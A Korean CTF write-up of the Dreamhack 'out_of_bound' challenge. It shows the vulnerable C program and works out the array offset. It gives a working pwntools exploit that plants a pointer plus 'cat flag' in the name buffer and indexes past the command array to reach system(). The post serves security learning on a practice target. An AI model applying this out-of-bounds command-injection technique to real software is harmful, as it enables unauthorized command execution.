---
slug: "out-of-bound"
title: "Dreamhack out_of_bound"
date: 2026-12-28
category: "시스템해킹"
section: "wargame"
tags: ["Dreamhack"]
excerpt: "저 flag를 읽어야 한다."
readingTime: 5
tier: ["bronze4"]
categories: ["Wargame", "#System-Hacking"]
mermaid: true
draft: false
---

## **1. 문제 설명**

![](assets/images/posts/Pasted%20image%2020261228231635.png)

---

## **2. 문제 해결 방법**



![](assets/images/posts/Pasted%20image%2020261228231807.png)
저 flag를 읽어야 한다.

```c
char name[16];

char *command[10] = { "cat",
    "ls",
    "id",
    "ps",
    "file ./oob" };
# .
# .
# (생략)
# .
# .

int main()
{
    int idx;
    initialize();

    printf("Admin name: ");
    read(0, name, sizeof(name));
    printf("What do you want?: ");
    scanf("%d", &idx);
    
    system(command[idx]);

    return 0;

}
```
그렇다면 소스코드를 먼저 보자
-> out of bound 문제이기에 결국인 저 `command[]`배열을 빠져 나가서 admin name을 입력하는 
`read(0, name, sizeof(name));` ←  여기까지 가야겠다고 판단했다.

주소 값을 확인하기 위해 ghidra 확인 
![](assets/images/posts/Pasted%20image%2020261228232836.png)
**name:** `0804a0ac`

![](assets/images/posts/Pasted%20image%2020261228232814.png)
**command:** `0804a060`

둘의 차이는 4C = 76 만큼 난다.

그런데 이때 `checksec` 이라는 툴을 활용하면 알 수 있듯이
![](assets/images/posts/Pasted%20image%2020261228233259.png)

아키텍처가 `i386 32 little` -> 32비트 x86 아키텍처를 의미한다.

해당 아키텍처에서의 모든 포인터는 4바이트이다. 따라서 76을 4바이트로 나누면 19칸이다.
그럼 커맨드의 시작 값으로부터 19칸을 가면 Name이 나올테니

name에 `cat flag`
command의 idx에 19를 넣으면 거길 읽고 답을 주지 않을까? 라고 생각했는데
![](assets/images/posts/Pasted%20image%2020261228234021.png)
안된다.

왜냐 이렇게 넣어버리면 해당 위치의 텍스트를 읽는게 아니라 포인터(주소값) 그 자체를 읽는다고 한다.

해당 환경에 있는 내용을 문자열로 인식하게 해야한다.
```python
from pwn import *

name_addr   = 0x0804a0ac      # name 버퍼 시작 주소
target_addr = name_addr + 4   # 실제 문자열을 저장할 위치 (name+4)

io = remote('host3.dreamhack.games', 15694)

# payload: [4바이트 주소][실행할 명령어 문자열]
payload  = p32(target_addr)       # 리틀엔디안으로 자동 변환해줌
payload += b'cat flag\x00'      # NULL 넣어서 문자열의 종료를 읽게함

io.recvuntil(b'Admin name: ')
io.send(payload)                  # read(0, name, 16) 부분 채움

io.recvuntil(b'What do you want?: ')
io.sendline(b'19')                # scanf("%d", &idx) 부분 채움

io.interactive()
```

페이로드에 `name` 주소 + 4를 하는 이유는 ,,,,,  

- **`command[19]` 읽기:**
    프로그램이 `system(command[19])`를 실행하면, `0x0804a0ac`(`name+0`)에서 4바이트 값인 `0x0804a0b0`을 꺼내 `system()` 함수에 넘겨줍니다.
    
- **문자열 실행:**
    `system(0x0804a0b0)`이 호출되면서, 해당 주소(`name+4`)에 적혀 있는 `"cat ./flag\0"` 문자열을 곧바로 명령어로 실행합니다.

-> 이렇게 보면 이해가 쉽다!

![](assets/images/posts/Pasted%20image%2020261229000057.png)
**최종 적용되는 페이로드 :** `b0 a0 04 08cat ./flag\x00`

++) 추가 지식 
- `system()`은 상자 맨 앞 4바이트를 무조건 '명령어가 적힌 곳의 위치(주소)'로 착각해서 읽음
- 그래서 해당 위치에 **cat ./flag**를 바로 입력하면 해당 명령어를 실행하는게 아니라 `system(0x20746163)` 이런식으로 엉뚱한 위치에 있는 무언가를 호출함 
		-> 근데 이러면 segmentation fault 뜨면서 죽음
- 그래서 주소값 먼저 지정해주고 해당 주소값을 참조해서 실행하라는 언질을 줘야함

---
## **3. 다음에 써먹을 것**

- `checksec` 으로 아키텍처 및 카나리 값 확인
- 특정 부분에 입력한 문자열을 읽게 하려면 `주소+문자열+NULL`이 돼야한다